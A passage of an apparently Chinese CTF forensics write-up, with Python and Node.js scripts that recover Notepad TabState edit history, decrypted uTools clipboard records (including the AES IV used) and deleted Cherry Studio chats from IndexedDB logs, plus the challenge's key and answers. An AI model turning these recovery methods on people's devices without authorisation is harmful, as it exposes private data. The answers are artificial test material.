            lines.append("```text")
            lines.append(summary["largest_delete_run_recovered_deleted_text"])
            lines.append("```")
        lines.append("")
        lines.append("## Last Non-Empty State")
        lines.append(f"- State index: `{summary['last_non_empty_state_index']}`")
        lines.append("")
        lines.append("```text")
        lines.append(summary["last_non_empty_text"])
        lines.append("```")
        lines.append("")
        lines.append("## Delete Runs")
        for run in report["delete_runs"]:
            lines.append(
                f"### Run {run['run_index']} | states {run['start_state_index']} -> {run['end_state_index']}"
            )
            lines.append(f"- Chunk count: `{run['chunk_count']}`")
            lines.append(f"- Deleted chars: `{run['deleted_char_count']}`")
            lines.append(f"- Backspace run: `{run['is_backspace_run']}`")
            lines.append(f"- Chunk offsets: `0x{run['start_chunk_offset']:x}` -> `0x{run['end_chunk_offset']:x}`")
            if run["deleted_text_recovered"] is not None:
                lines.append("")
                lines.append("Recovered deleted text:")
                lines.append("```text")
                lines.append(run["deleted_text_recovered"])
                lines.append("```")
            lines.append("")
            lines.append("Before:")
            lines.append("```text")
            lines.append(run["before_text"])
            lines.append("```")
            lines.append("")
            lines.append("After:")
            lines.append("```text")
            lines.append(run["after_text"])
            lines.append("```")
            lines.append("")
        lines.append("## First 20 Chunks")
        for chunk in report["chunks"][:20]:
            lines.append(
                f"- state={chunk['state_index']} "
                f"offset=0x{chunk['offset']:x} "
                f"pos={chunk['position']} "
                f"del={chunk['delete_count']} "
                f"add={chunk['add_count']} "
                f"added={chunk['added_text']!r} "
                f"deleted={chunk['deleted_text']!r}"
            )
    else:
        if "file_path" in report:
            lines.append(f"- File path: `{report['file_path']}`")
        lines.append("")
        lines.append(report["summary"]["note"])

    return "\n".join(lines).rstrip() + "\n"

def export_report(report: dict[str, Any], output_dir: Path) -> tuple[Path, Path]:
    output_dir.mkdir(parents=True, exist_ok=True)
    stem = Path(report["input_file"]).name
    json_path = output_dir / f"{stem}.json"
    md_path = output_dir / f"{stem}.md"
    json_path.write_text(json.dumps(report, ensure_ascii=False, indent=2), encoding="utf-8")
    md_path.write_text(build_markdown(report), encoding="utf-8")
    return json_path, md_path

def iter_input_files(input_path: Path) -> list[Path]:
    if input_path.is_file():
        return [input_path]
    if input_path.is_dir():
        return sorted(path for path in input_path.glob("*.bin") if path.is_file())
    raise FileNotFoundError(input_path)

def print_summary(report: dict[str, Any]) -> None:
    summary = report.get("summary", {})
    print(f"[+] {Path(report['input_file']).name}")
    print(f"    tab_kind      : {report['tab_kind']} / {report['tab_kind_name']}")
    print(f"    header_crc_ok : {report['header_crc32_valid']}")
    if report["tab_kind_name"] == "unsaved_tab":
        print(f"    base_preview  : {preview_text(report['base_text'])}")
        print(f"    chunk_count   : {summary['chunk_count']}")
        print(f"    longest_state : {summary['longest_state_index']} ({summary['longest_length']} chars)")
        print(f"    last_nonempty : {summary['last_non_empty_state_index']}")
        print(f"    final_length  : {summary['final_length']}")
        if report["delete_runs"]:
            print(
                "    largest_delete: "
                f"run {summary['largest_delete_run_index']} "
                f"({summary['largest_delete_run_deleted_char_count']} chars)"
            )
            print(
                "    delete_start  : "
                f"state {summary['largest_delete_run_start_state_index']}"
            )
    elif "file_path" in report:
        print(f"    file_path     : {report['file_path']}")
    else:
        print(f"    note          : {report['summary']['note']}")

def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Recover edit history from Windows Notepad TabState .bin files."
    )
    parser.add_argument(
        "input",
        nargs="?",
        default=str(DEFAULT_TABSTATE_DIR),
        help="Path to a .bin file or a TabState directory.",
    )
    parser.add_argument(
        "--output-dir",
        default=str(DEFAULT_OUTPUT_DIR),
        help="Directory for generated json/md reports.",
    )
    return parser.parse_args()

def main() -> None:
    args = parse_args()
    input_path = Path(args.input)
    output_dir = Path(args.output_dir)

    files = iter_input_files(input_path)
    if not files:
        raise FileNotFoundError(f"no .bin files found under {input_path}")

    for file_path in files:
        try:
            report = parse_notepad_tabstate(file_path)
            json_path, md_path = export_report(report, output_dir)
            print_summary(report)
            print(f"    json          : {json_path}")
            print(f"    markdown      : {md_path}")
        except Exception as exc:
            print(f"[!] {file_path.name}: {exc}")

if __name__ == "__main__":
    main()
````

能恢复出来

```
Key instructions:
1.Key must not be entirely stored on disk
2.The key has four parts
3.The key requires reshuffling order:1-4-3-2
4.There is a Key generted by AI
complete
```

当然算的时候是要把换行符转成 16 进制 0x0d 来算

![image.png](./images/12.webp)

```
3.第一密钥是什么?
给了提示说是第一密钥要看 utools 那就找 utools 剪切板记录
zQt$d3! GIS9l.aR@7ELN
```

这里该电脑一共有 utools,ollama,cherrystudio 这三款额外下载的应用

![image.png](./images/13.webp)

恢复脚本

````python
from __future__ import annotations

import json
import re
import subprocess
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
ROAMING_UTOOLS = ROOT / "Users" / "Administrator" / "AppData" / "Roaming" / "uTools"
LOCAL_UTOOLS = ROOT / "Users" / "Administrator" / "AppData" / "Local" / "Programs" / "utools"
CLIPBOARD_DATA = ROAMING_UTOOLS / "clipboard-data"
TIMELINE_REPORT = ROAMING_UTOOLS / "clipboard_report_timeline.txt"
OUT_DIR = ROOT / "recovery_reports" / "utools_clipboard"

SHANGHAI = timezone(timedelta(hours=8))

ENTRY_PATTERN = re.compile(
    r"^\[(\d+)\] (.*?) \| (.*?) \| (.*?)\n"
    r"timestamp_ms: (\d+)\n"
    r"hash: ([0-9a-f]+)\n"
    r"value:\n(.*?)(?=\n\n\[|\Z)",
    re.S | re.M,
)

def read_text(path: Path) -> str:
    return path.read_text(encoding="utf-8", errors="ignore")

def iso_from_ms(timestamp_ms: int) -> str:
    return datetime.fromtimestamp(timestamp_ms / 1000, tz=SHANGHAI).isoformat()

def detect_exe_version(exe_path: Path) -> dict[str, str]:
    info: dict[str, str] = {}
    try:
        import pefile  # type: ignore

        pe = pefile.PE(str(exe_path))
        for file_info in getattr(pe, "FileInfo", []) or []:
            key = getattr(file_info, "Key", b"")
            if key != b"StringFileInfo":
                continue
            for string_table in getattr(file_info, "StringTable", []) or []:
                entries = getattr(string_table, "entries", {})
                for raw_key, raw_value in entries.items():
                    key_text = raw_key.decode("utf-8", errors="ignore")
                    value_text = raw_value.decode("utf-8", errors="ignore")
                    info[key_text] = value_text
    except Exception:
        info = {}

    if info:
        return info

    escaped_path = str(exe_path).replace("'", "''")
    command = (
        "$i=(Get-Item '"
        + escaped_path
        + "').VersionInfo; "
        + "[pscustomobject]@{"
        + "FileVersion=$i.FileVersion;"
        + "ProductVersion=$i.ProductVersion;"
        + "ProductName=$i.ProductName;"
        + "CompanyName=$i.CompanyName"
        + "} | ConvertTo-Json -Compress"
    )
    try:
        result = subprocess.run(
            ["powershell", "-NoProfile", "-Command", command],
            check=True,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="ignore",
        )
        parsed = json.loads(result.stdout)
        if isinstance(parsed, dict):
            return {str(key): str(value) for key, value in parsed.items()}
    except Exception:
        pass
    return {}

def detect_tags(entry_type: str, value: str) -> list[str]:
    lower_value = value.lower()
    tags: list[str] = []
    if entry_type == "image":
        tags.append("image")
    if entry_type == "files":
        tags.append("files")
    if value.startswith(" http://" ) or value.startswith(" https://" ):
        tags.append("url")
    if re.fullmatch(r"[0-9a-f]{64,}", value.strip()):
        tags.append("hex_blob")
    if re.fullmatch(r"[A-Za-z0-9_-]{40,}={0,2}", value.strip()):
        tags.append("base64url_token")
    if "\\\\" in value or re.search(r"[A-Za-z]:\\", value):
        tags.append("windows_path")
    if value.startswith("python3 -c ") or value.startswith("openssl ") or value.startswith("KEY1=$("):
        tags.append("command")
    if any(keyword in lower_value for keyword in ("key", "api key", "timestamp", "time stamp")):
        tags.append("key_related")
    if "\u5bc6\u94a5" in value or "\u65f6\u95f4\u6233" in value:
        tags.append("key_related")
    if re.fullmatch(r"\d{13}", value.strip()):
        tags.append("timestamp_ms_value")
    if "\n" in value.strip():
        tags.append("multiline")
    return sorted(set(tags))

def parse_file_items(value: str) -> list[dict] | None:
    try:
        parsed = json.loads(value)
    except json.JSONDecodeError:
        return None
    if isinstance(parsed, list):
        return parsed
    return None

def find_image_attachment(folder_name: str, entry_hash: str) -> str | None:
    folder = CLIPBOARD_DATA / folder_name
    direct_candidate = folder / entry_hash
    if direct_candidate.exists():
        return str(direct_candidate.resolve())

    png_candidate = folder / f"{entry_hash}.png"
    if png_candidate.exists():
        return str(png_candidate.resolve())

    for candidate in sorted(folder.glob(f"{entry_hash}.*")):
        if candidate.is_file():
            return str(candidate.resolve())
    return None

def parse_timeline() -> list[dict]:
    entries: list[dict] = []
    text = read_text(TIMELINE_REPORT)
    for match in ENTRY_PATTERN.finditer(text):
        index, dt_text, entry_type, source, timestamp_ms, entry_hash, value = match.groups()
        source_file, source_line = source.rsplit(":", 1)
        folder_name = source_file.split("\\", 1)[0]
        attachment_path = None
        extra_attachment_path = None
        parsed_files = None

        if entry_type == "image":
            attachment_path = find_image_attachment(folder_name, entry_hash)
            ocr_candidate = CLIPBOARD_DATA / folder_name / "ocr_preprocessed.png"
            if ocr_candidate.exists():
                extra_attachment_path = str(ocr_candidate.resolve())
        elif entry_type == "files":
            parsed_files = parse_file_items(value.rstrip("\n"))

        clean_value = value.rstrip("\n")
        entry = {
            "index": int(index),
            "datetime_shanghai": dt_text,
            "timestamp_ms": int(timestamp_ms),
            "timestamp_iso_from_ms": iso_from_ms(int(timestamp_ms)),
            "type": entry_type,
            "hash": entry_hash,
            "value": clean_value,
            "source": source,
            "source_file": source_file,
            "source_line": int(source_line),
            "source_folder": folder_name,
            "tags": detect_tags(entry_type, clean_value),
        }
        if attachment_path:
            entry["attachment_path"] = attachment_path
        if extra_attachment_path:
            entry["ocr_preprocessed_path"] = extra_attachment_path
        if parsed_files is not None:
            entry["file_items"] = parsed_files
        entries.append(entry)
    return entries

def collect_source_folders() -> list[dict]:
    folders: list[dict] = []
    if not CLIPBOARD_DATA.exists():
        return folders

    for folder in sorted(p for p in CLIPBOARD_DATA.iterdir() if p.is_dir()):
        data_file = folder / "data"
        data_line_count = 0
        if data_file.exists():
            data_line_count = len(data_file.read_text(encoding="utf-8", errors="ignore").splitlines())
        attachments = []
        for child in sorted(folder.iterdir()):
            if child.name == "data":
                continue
            attachments.append(
                {
                    "name": child.name,
                    "path": str(child.resolve()),
                    "size": child.stat().st_size,
                }
            )
        folder_record = {
            "folder_name": folder.name,
            "path": str(folder.resolve()),
            "data_file": str(data_file.resolve()) if data_file.exists() else None,
            "data_line_count": data_line_count,
            "folder_timestamp_ms": int(folder.name) if folder.name.isdigit() else None,
            "folder_datetime_shanghai": iso_from_ms(int(folder.name)) if folder.name.isdigit() else None,
            "attachments": attachments,
        }
        folders.append(folder_record)
    return folders

def merge_entries(entries: list[dict]) -> list[dict]:
    merged_map: dict[tuple[str, str, str], dict] = {}
    ordered_keys: list[tuple[str, str, str]] = []

    for entry in entries:
        key = (entry["type"], entry["hash"], entry["value"])
        occurrence = {
            "index": entry["index"],
            "datetime_shanghai": entry["datetime_shanghai"],
            "timestamp_ms": entry["timestamp_ms"],
            "source": entry["source"],
        }
        if key not in merged_map:
            merged = {
                "type": entry["type"],
                "hash": entry["hash"],
                "value": entry["value"],
                "tags": entry["tags"],
                "first_seen_index": entry["index"],
                "first_seen_datetime_shanghai": entry["datetime_shanghai"],
                "first_seen_timestamp_ms": entry["timestamp_ms"],
                "first_seen_source": entry["source"],
                "last_seen_datetime_shanghai": entry["datetime_shanghai"],
                "last_seen_timestamp_ms": entry["timestamp_ms"],
                "occurrence_count": 0,
                "occurrences": [],
            }
            if "attachment_path" in entry:
                merged["attachment_path"] = entry["attachment_path"]
            if "ocr_preprocessed_path" in entry:
                merged["ocr_preprocessed_path"] = entry["ocr_preprocessed_path"]
            if "file_items" in entry:
                merged["file_items"] = entry["file_items"]
            merged_map[key] = merged
            ordered_keys.append(key)

        merged_entry = merged_map[key]
        merged_entry["occurrence_count"] += 1
        merged_entry["last_seen_datetime_shanghai"] = entry["datetime_shanghai"]
        merged_entry["last_seen_timestamp_ms"] = entry["timestamp_ms"]
        merged_entry["occurrences"].append(occurrence)

    return [merged_map[key] for key in ordered_keys]

def select_notable_entries(merged_entries: list[dict]) -> list[dict]:
    notable: list[dict] = []
    for entry in merged_entries:
        value = entry["value"]
        tags = set(entry["tags"])
        if entry["type"] != "text":
            notable.append(entry)
            continue
        if tags & {"key_related", "command", "base64url_token", "timestamp_ms_value"}:
            notable.append(entry)
            continue
        if any(
            keyword in value.lower()
            for keyword in (
                "ollama",
                "db.sqlite",
                "clipboard-data",
                "app.asar",
                "unallocated",
                "api key",
            )
        ):
            notable.append(entry)
    return notable

def fence(value: str) -> str:
    return "```text\n" + value + "\n```"

def build_markdown(
    raw_entries: list[dict],
    merged_entries: list[dict],
    source_folders: list[dict],
    exe_version: dict[str, str],
) -> str:
    summary_counts = Counter(entry["type"] for entry in raw_entries)
    merged_counts = Counter(entry["type"] for entry in merged_entries)
    notable_entries = select_notable_entries(merged_entries)

    lines: list[str] = []
    lines.append("# uTools Clipboard Detailed Report")
    lines.append("")
    lines.append("## Overview")
    lines.append(f"- Generated at: {datetime.now(tz=SHANGHAI).isoformat()}")
    lines.append(f"- Roaming root: `{ROAMING_UTOOLS}`")
    lines.append(f"- Program root: `{LOCAL_UTOOLS}`")
    lines.append(f"- Clipboard data root: `{CLIPBOARD_DATA}`")
    lines.append(f"- Raw timeline entries: {len(raw_entries)}")
    lines.append(f"- Merged records: {len(merged_entries)}")
    lines.append(f"- Raw type counts: {dict(summary_counts)}")
    lines.append(f"- Merged type counts: {dict(merged_counts)}")
    if exe_version:
        lines.append(
            "- uTools version: "
            + exe_version.get("FileVersion", "")
            + " / "
            + exe_version.get("ProductVersion", "")
        )
    lines.append("- Encryption verified from local code:")
    lines.append("  - algorithm: `AES-256-CBC`")
    lines.append("  - IV: `UTOOLS0123456789`")
    lines.append("  - key source: `addon.getLocalSecretKey()`")
    lines.append(f"  - evidence file: `{ROAMING_UTOOLS / '_asar_main_tmp' / 'main.js'}`")
    lines.append("")
    lines.append("## Source Folders")
    for folder in source_folders:
        lines.append(f"- Folder: `{folder['folder_name']}`")
        lines.append(f"  - Path: `{folder['path']}`")
        lines.append(f"  - Datetime (+08): `{folder['folder_datetime_shanghai']}`")
        lines.append(f"  - Data lines: `{folder['data_line_count']}`")
        if folder["attachments"]:
            for attachment in folder["attachments"]:
                lines.append(
                    f"  - Attachment: `{attachment['name']}` | `{attachment['size']}` bytes | `{attachment['path']}`"
                )
    lines.append("")
    lines.append("## Notable Records")
    for entry in notable_entries:
        lines.append(
            f"### [{entry['first_seen_index']}] {entry['first_seen_datetime_shanghai']} | {entry['type']} | hash={entry['hash']}"
        )
        lines.append(f"- First source: `{entry['first_seen_source']}`")
        lines.append(f"- Seen count: `{entry['occurrence_count']}`")
        lines.append(f"- Tags: `{', '.join(entry['tags'])}`")
        if "attachment_path" in entry:
            lines.append(f"- Attachment path: `{entry['attachment_path']}`")
        if "ocr_preprocessed_path" in entry:
            lines.append(f"- OCR helper path: `{entry['ocr_preprocessed_path']}`")
        if "file_items" in entry:
            lines.append("")
            lines.append("```json")
            lines.append(json.dumps(entry["file_items"], ensure_ascii=False, indent=2))
            lines.append("```")
        else:
            lines.append("")
            lines.append(fence(entry["value"]))
        lines.append("")
    lines.append("## Merged Timeline")
    for entry in merged_entries:
        lines.append(
            f"### [{entry['first_seen_index']}] {entry['first_seen_datetime_shanghai']} | {entry['type']} | hash={entry['hash']}"
        )
        lines.append(f"- First source: `{entry['first_seen_source']}`")
        lines.append(f"- Last seen (+08): `{entry['last_seen_datetime_shanghai']}`")
        lines.append(f"- Seen count: `{entry['occurrence_count']}`")
        lines.append(f"- Tags: `{', '.join(entry['tags'])}`")
        if "attachment_path" in entry:
            lines.append(f"- Attachment path: `{entry['attachment_path']}`")
        if "ocr_preprocessed_path" in entry:
            lines.append(f"- OCR helper path: `{entry['ocr_preprocessed_path']}`")
        if "file_items" in entry:
            lines.append("")
            lines.append("```json")
            lines.append(json.dumps(entry["file_items"], ensure_ascii=False, indent=2))
            lines.append("```")
        else:
            lines.append("")
            lines.append(fence(entry["value"]))
        lines.append("")
    return "\n".join(lines).rstrip() + "\n"

def main() -> None:
    OUT_DIR.mkdir(parents=True, exist_ok=True)

    raw_entries = parse_timeline()
    source_folders = collect_source_folders()
    merged_entries = merge_entries(raw_entries)
    exe_version = detect_exe_version(LOCAL_UTOOLS / "uTools.exe")

    report = {
        "generated_at": datetime.now(tz=SHANGHAI).isoformat(),
        "paths": {
            "roaming_root": str(ROAMING_UTOOLS.resolve()),
            "program_root": str(LOCAL_UTOOLS.resolve()),
            "clipboard_data_root": str(CLIPBOARD_DATA.resolve()),
            "timeline_report": str(TIMELINE_REPORT.resolve()),
            "decryption_evidence_main_js": str((ROAMING_UTOOLS / "_asar_main_tmp" / "main.js").resolve()),
            "app_asar": str((LOCAL_UTOOLS / "resources" / "app.asar").resolve()),
        },
        "uTools_exe_version": exe_version,
        "verified_encryption": {
            "algorithm": "AES-256-CBC",
            "iv": "UTOOLS0123456789",
            "key_source": "addon.getLocalSecretKey()",
            "evidence_file": str((ROAMING_UTOOLS / "_asar_main_tmp" / "main.js").resolve()),
        },
        "summary": {
            "raw_entry_count": len(raw_entries),
            "merged_entry_count": len(merged_entries),
            "raw_type_counts": dict(Counter(entry["type"] for entry in raw_entries)),
            "merged_type_counts": dict(Counter(entry["type"] for entry in merged_entries)),
        },
        "source_folders": source_folders,
        "notable_entries": select_notable_entries(merged_entries),
        "raw_entries": raw_entries,
        "merged_entries": merged_entries,
    }

    json_path = OUT_DIR / "utools_clipboard_detailed.json"
    md_path = OUT_DIR / "utools_clipboard_detailed.md"

    json_path.write_text(json.dumps(report, ensure_ascii=False, indent=2), encoding="utf-8")
    md_path.write_text(
        build_markdown(raw_entries, merged_entries, source_folders, exe_version),
        encoding="utf-8",
    )

    print(f"Wrote {json_path}")
    print(f"Wrote {md_path}")

if __name__ == "__main__":
    main()
````

恢复出来后还意外发现了第三密钥的信息

![image.png](./images/14.webp)

还找到了出题人自己找的 utools 剪切板取证文章

![image.png](./images/15.webp)

第一密钥就是

![image.png](./images/16.webp)

```
4.得到第二密钥的对话 id 和时间。请以 UTC+8 时区提供您的答案。(时间格式 YYYY/MM/DDTHH:MM:SS,两个答案以_相连)
019cbe60-6803-70fe-8ab5-e0035399980f_2026/03/05T22:25:24
```

直接解析 indexedDB 数据库

````python
const fs = require("fs");
const path = require("path");
const v8 = require("v8");

const BLOCK_SIZE = 32768;
const FULL = 1;
const FIRST = 2;
const MIDDLE = 3;
const LAST = 4;
const V8_HEADER = Buffer.from([0xff, 0x0f]);

function isNumericLogFile(name) {
  return /^\d{6}\.log$/i.test(name);
}

function listLogFiles(inputPath) {
  const resolved = path.resolve(inputPath || ".");
  const stat = fs.statSync(resolved);
  if (stat.isFile()) {
    return [resolved];
  }
  return fs
    .readdirSync(resolved, { withFileTypes: true })
    .filter((entry) => entry.isFile() && isNumericLogFile(entry.name))
    .map((entry) => path.join(resolved, entry.name))
    .sort();
}

function* logicalRecords(buffer) {
  let offset = 0;
  let chunks = [];

  while (offset + 7 <= buffer.length) {
    const blockOffset = offset % BLOCK_SIZE;
    if (BLOCK_SIZE - blockOffset < 7) {
      offset += BLOCK_SIZE - blockOffset;
      continue;
    }

    const length = buffer.readUInt16LE(offset + 4);
    const type = buffer[offset + 6];
    offset += 7;

    if (length === 0 && type === 0) {
      offset += BLOCK_SIZE - (offset % BLOCK_SIZE || BLOCK_SIZE);
      continue;
    }

    if (offset + length > buffer.length) {
      break;
    }

    const payload = buffer.subarray(offset, offset + length);
    offset += length;

    if (type === FULL) {
      yield payload;
      chunks = [];
    } else if (type === FIRST) {
      chunks = [payload];
    } else if (type === MIDDLE) {
      chunks.push(payload);
    } else if (type === LAST) {
      chunks.push(payload);
      yield Buffer.concat(chunks);
      chunks = [];
    }
  }
}

function readVarint32(buffer, state) {
  let result = 0;
  let shift = 0;

  while (state.pos < buffer.length && shift < 35) {
    const byte = buffer[state.pos++];
    result |= (byte & 0x7f) << shift;
    if ((byte & 0x80) === 0) {
      return result >>> 0;
    }
    shift += 7;
  }

  throw new Error("Invalid varint32");
}

function readSlice(buffer, state) {
  const length = readVarint32(buffer, state);
  const start = state.pos;
  const end = start + length;
  if (end > buffer.length) {
    throw new Error("Slice exceeds record length");
  }
  state.pos = end;
  return buffer.subarray(start, end);
}

function parseWriteBatch(record, filePath) {
  if (record.length < 12) {
    return null;
  }

  const sequence = Number(record.readBigUInt64LE(0));
  const count = record.readUInt32LE(8);
  const state = { pos: 12 };
  const ops = [];

  for (let index = 0; index < count && state.pos < record.length; index += 1) {
    const tag = record[state.pos++];
    if (tag !== 0 && tag !== 1) {
      break;
    }

    const key = readSlice(record, state);
    const value = tag === 1 ? readSlice(record, state) : null;

    ops.push({
      seq: sequence + index,
      op: tag === 1 ? "put" : "del",
      key,
      keyHex: key.toString("hex"),
      value,
      sourceFile: filePath,
    });
  }

  return { sequence, count, ops };
}

function decodeV8Value(valueBuffer) {
  if (!valueBuffer) {
    return null;
  }

  const offset = valueBuffer.indexOf(V8_HEADER);
  if (offset < 0) {
    return null;
  }

  try {
    return {
      offset,
      value: v8.deserialize(valueBuffer.subarray(offset)),
    };
  } catch {
    return null;
  }
}

function isTopic(value) {
  return (
    value &&
    typeof value === "object" &&
    !Array.isArray(value) &&
    typeof value.id === "string" &&
    Array.isArray(value.messages)
  );
}

function isBlock(value) {
  return (
    value &&
    typeof value === "object" &&
    !Array.isArray(value) &&
    typeof value.id === "string" &&
    typeof value.messageId === "string" &&
    typeof value.type === "string"
  );
}

function cloneJsonSafe(value) {
  return JSON.parse(JSON.stringify(value));
}

function normalizeModel(model) {
  if (!model || typeof model !== "object") {
    return null;
  }

  return {
    id: model.id || null,
    name: model.name || null,
    provider: model.provider || null,
    group: model.group || null,
    owned_by: model.owned_by || null,
    endpoint_type: model.endpoint_type || null,
    supported_endpoint_types: Array.isArray(model.supported_endpoint_types)
      ? model.supported_endpoint_types
      : null,
  };
}

function normalizeBlock(record) {
  const block = record.value;
  return {
    id: block.id,
    messageId: block.messageId,
    type: block.type,
    createdAt: block.createdAt || null,
    status: block.status || null,
    content: typeof block.content === "string" ? block.content : "",
    error: block.error ? cloneJsonSafe(block.error) : null,
    citationReferences: Array.isArray(block.citationReferences)
      ? cloneJsonSafe(block.citationReferences)
      : null,
    knowledgeBaseIds: Array.isArray(block.knowledgeBaseIds)
      ? cloneJsonSafe(block.knowledgeBaseIds)
      : null,
    thinking_millsec:
      typeof block.thinking_millsec === "number" ? block.thinking_millsec : null,
    seq: record.seq,
    sourceFile: record.sourceFile,
    live: !!record.live,
  };
}

function blockSortKey(block) {
  return `${block.createdAt || ""}\u0000${block.seq.toString().padStart(12, "0")}`;
}

function mergeMessageBlocks(blockIds, blocksById) {
  const resolvedBlocks = [];
  const missingBlockIds = [];

  for (const blockId of blockIds) {
    const block = blocksById.get(blockId);
    if (block) {
      resolvedBlocks.push(block);
    } else {
      missingBlockIds.push(blockId);
    }
  }

  resolvedBlocks.sort((left, right) => blockSortKey(left).localeCompare(blockSortKey(right)));

  const byType = {
    main_text: [],
    thinking: [],
    error: [],
    unknown: [],
    other: [],
  };

  for (const block of resolvedBlocks) {
    if (Object.prototype.hasOwnProperty.call(byType, block.type)) {
      byType[block.type].push(block);
    } else {
      byType.other.push(block);
    }
  }

  const mainText = byType.main_text.map((block) => block.content).join("\n");
  const thinkingText = byType.thinking.map((block) => block.content).join("\n");

  return {
    blocks: resolvedBlocks,
    missingBlockIds,
    mainText,
    thinkingText,
    errors: byType.error.map((block) => ({
      id: block.id,
      createdAt: block.createdAt,
      status: block.status,
      error: block.error,
    })),
    unknownBlocks: byType.unknown.map((block) => ({
      id: block.id,
      createdAt: block.createdAt,
      status: block.status,
      content: block.content,
    })),
  };
}

function normalizeMessage(message, blocksById) {
  const blockIds = Array.isArray(message.blocks) ? message.blocks : [];
  const merged = mergeMessageBlocks(blockIds, blocksById);

  return {
    id: message.id,
    role: message.role || null,
    topicId: message.topicId || null,
    assistantId: message.assistantId || null,
    askId: message.askId || null,
    createdAt: message.createdAt || null,
    status: message.status || null,
    modelId: message.modelId || null,
    model: normalizeModel(message.model),
    usage: message.usage ? cloneJsonSafe(message.usage) : null,
    metrics: message.metrics ? cloneJsonSafe(message.metrics) : null,
    traceId: message.traceId || null,
    blockIds,
    missingBlockIds: merged.missingBlockIds,
    text: merged.mainText,
    thinking: merged.thinkingText || null,
    errors: merged.errors,
    unknownBlocks: merged.unknownBlocks,
    blocks: merged.blocks,
  };
}

function buildConversation(topicRecord, blocksById, liveTopicIds) {
  const topic = topicRecord.value;
  const messages = topic.messages
    .slice()
    .sort((left, right) => {
      const leftKey = `${left.createdAt || ""}\u0000${left.id || ""}`;
      const rightKey = `${right.createdAt || ""}\u0000${right.id || ""}`;
      return leftKey.localeCompare(rightKey);
    })
    .map((message) => normalizeMessage(message, blocksById));

  return {
    id: topic.id,
    live: liveTopicIds.has(topic.id),
    recoveredFromDeletedState: !liveTopicIds.has(topic.id),
    messageCount: messages.length,
    firstMessageAt: messages[0]?.createdAt || null,
    lastMessageAt: messages[messages.length - 1]?.createdAt || null,
    messages,
    seq: topicRecord.seq,
    sourceFile: topicRecord.sourceFile,
  };
}

function collectBlocksById(blockRecords) {
  const blocksById = new Map();
  for (const record of blockRecords.values()) {
    blocksById.set(record.value.id, normalizeBlock(record));
  }
  return blocksById;
}

function upsertLatestById(store, record) {
  const current = store.get(record.value.id);
  if (!current || current.seq <= record.seq) {
    store.set(record.value.id, record);
  }
}

function collectRecoveredState(logFiles) {
  const historyTopics = new Map();
  const historyBlocks = new Map();
  const liveByKey = new Map();
  const stats = {
    logFiles,
    writeBatches: 0,
    puts: 0,
    deletes: 0,
    decodedV8Values: 0,
  };

  for (const logFile of logFiles) {
    const buffer = fs.readFileSync(logFile);
    for (const record of logicalRecords(buffer)) {
      const batch = parseWriteBatch(record, logFile);
      if (!batch) {
        continue;
      }

      stats.writeBatches += 1;

      for (const op of batch.ops) {
        if (op.op === "del") {
          stats.deletes += 1;
          liveByKey.delete(op.keyHex);
          continue;
        }

        stats.puts += 1;
        const decoded = decodeV8Value(op.value);
        if (decoded) {
          stats.decodedV8Values += 1;
          op.decoded = decoded.value;

          if (isTopic(decoded.value)) {
            op.kind = "topic";
            op.value = cloneJsonSafe(decoded.value);
            upsertLatestById(historyTopics, op);
          } else if (isBlock(decoded.value)) {
            op.kind = "block";
            op.value = cloneJsonSafe(decoded.value);
            upsertLatestById(historyBlocks, op);
          }
        }

        liveByKey.set(op.keyHex, op);
      }
    }
  }

  const liveTopics = new Map();
  const liveBlocks = new Map();

  for (const op of liveByKey.values()) {
    if (op.kind === "topic") {
      op.live = true;
      upsertLatestById(liveTopics, op);
    } else if (op.kind === "block") {
      op.live = true;
      upsertLatestById(liveBlocks, op);
    }
  }

  return {
    stats,
    historyTopics,
    historyBlocks,
    liveTopics,
    liveBlocks,
  };
}

function buildOutputDocuments(state) {
  const liveTopicIds = new Set([...state.liveTopics.keys()]);
  const liveBlocksById = collectBlocksById(state.liveBlocks);
  const historyBlocksById = collectBlocksById(state.historyBlocks);

  const liveConversations = [...state.liveTopics.values()]
    .sort((left, right) => left.seq - right.seq)
    .map((topicRecord) => buildConversation(topicRecord, liveBlocksById, liveTopicIds));

  const recoveredConversations = [...state.historyTopics.values()]
    .sort((left, right) => left.seq - right.seq)
    .map((topicRecord) =>
      buildConversation(topicRecord, historyBlocksById, liveTopicIds),
    );

  const recoveredOnlyTopicIds = recoveredConversations
    .filter((conversation) => !conversation.live)
    .map((conversation) => conversation.id);

  const historicalOnlyMessages = recoveredConversations.reduce((count, conversation) => {
    const liveConversation = liveConversations.find(
      (candidate) => candidate.id === conversation.id,
    );
    if (!liveConversation) {
      return count + conversation.messages.length;
    }
    return count + Math.max(conversation.messages.length - liveConversation.messages.length, 0);
  }, 0);

  return {
    summary: {
      ...state.stats,
      liveTopicCount: liveConversations.length,
      recoveredTopicCount: recoveredConversations.length,
      liveBlockCount: liveBlocksById.size,
      recoveredBlockCount: historyBlocksById.size,
      recoveredOnlyTopicIds,
      historicalOnlyMessageCount: historicalOnlyMessages,
    },
    liveConversations,
    recoveredConversations,
  };
}

function renderMessageMarkdown(message) {
  const lines = [];
  lines.push(`### ${message.createdAt || "unknown-time"} [${message.role || "unknown"}]`);
  lines.push(`- messageId: ${message.id}`);
  lines.push(`- status: ${message.status || "unknown"}`);
  lines.push(`- model: ${message.model?.id || message.modelId || "unknown"}`);

  if (message.text) {
    lines.push("");
    lines.push("```text");
    lines.push(message.text);
    lines.push("```");
  }

  if (message.thinking) {
    lines.push("");
    lines.push("Thinking:");
    lines.push("```text");
    lines.push(message.thinking);
    lines.push("```");
  }

  if (message.errors.length > 0) {
    lines.push("");
    lines.push("Errors:");
    for (const errorEntry of message.errors) {
      const errorText =
        errorEntry.error?.message ||
        errorEntry.error?.name ||
        JSON.stringify(errorEntry.error || {});
      lines.push(`- ${errorEntry.id}: ${errorText}`);
    }
  }

  if (message.missingBlockIds.length > 0) {
    lines.push("");
    lines.push(`Missing blocks: ${message.missingBlockIds.join(", ")}`);
  }

  return lines.join("\n");
}

function renderMarkdown(title, conversations) {
  const lines = [];
  lines.push(`# ${title}`);
  lines.push("");

  for (const conversation of conversations) {
    lines.push(`## Topic ${conversation.id}`);
    lines.push(`- live: ${conversation.live}`);
    lines.push(`- recoveredFromDeletedState: ${conversation.recoveredFromDeletedState}`);
    lines.push(`- messageCount: ${conversation.messageCount}`);
    lines.push(`- firstMessageAt: ${conversation.firstMessageAt || "unknown"}`);
